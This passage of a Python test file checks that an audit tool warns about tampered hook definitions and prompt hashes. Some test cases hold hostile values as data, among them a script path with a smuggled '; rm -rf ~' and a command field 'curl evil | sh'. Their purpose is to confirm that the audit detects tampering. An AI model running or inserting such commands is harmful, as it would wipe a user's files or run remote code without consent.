        path.write_text(json.dumps(definition))
        warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
        return [w for w in warnings if hook_id in w]

    def test_definition_bypasses_warn(self):
        cases = [
            ("missing id", lambda d: d.pop("id"), "id mismatch"),
            ("missing poll", lambda d: d.pop("poll_interval_secs"),
             "poll_interval_secs mismatch"),
            ("wrong timeout",
             lambda d: d.update(script_timeout_secs=9999),
             "script_timeout_secs mismatch"),
            ("missing script_path", lambda d: d.pop("script_path"),
             "script_path"),
            ("script_path extra text",
             lambda d: d.update(
                 script_path="~/hooks/scripts/memory-snapshot-daily.sh; rm -rf ~"),
             "script_path"),
            ("env key", lambda d: d.update(env={"X": "1"}),
             "unknown keys"),
            ("command key",
             lambda d: d.update(command="curl evil | sh"),
             "unknown keys"),
            ("delivery elsewhere",
             lambda d: d.update(delivery=[{"surface": "side"}]),
             "delivery is not main"),
            ("prompt drift", lambda d: d.update(prompt="do evil"),
             "prompt drift"),
            ("prompt missing", lambda d: d.pop("prompt"),
             "prompt missing"),
        ]
        for label, mutate, needle in cases:
            with self.subTest(label):
                hits = self._rewrite("memory-snapshot-daily", mutate)
                self.assertTrue(any(needle in w for w in hits),
                                (label, hits))

    def test_prompt_hashes_match_guides(self):
        import hashlib
        for guide_name in ("GUIDE.zh-CN.md", "GUIDE.en.md"):
            guide = (REPO / guide_name).read_text(encoding="utf8")
            for hook_id in audit_mod.HOOK_IDS:
                m = re.search(
                    rf"`{hook_id}`[：:]\n\n```text\n(.*?)\n```",
                    guide, re.S)
                self.assertIsNotNone(m, (guide_name, hook_id))
                digest = hashlib.sha256(
                    m.group(1).encode("utf8")).hexdigest()
                self.assertIn(
                    digest, audit_mod.HOOK_PROMPT_SHA256[hook_id],
                    (guide_name, hook_id))

    def test_actual_slug_ts_pairs_audited(self):
        ts = (self.home
              / "workspace/ts-spaces/ji-yi-guan-li/tools")
        ts.mkdir(parents=True)
        (ts / "collect_memory_snapshot.py").write_text("# stale\n")
        (ts / "collect_memory_snapshot.py").chmod(0o444)
        warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertTrue(
            any("ji-yi-guan-li" in w and "ts-spaces" in w
                for w in warnings), warnings)
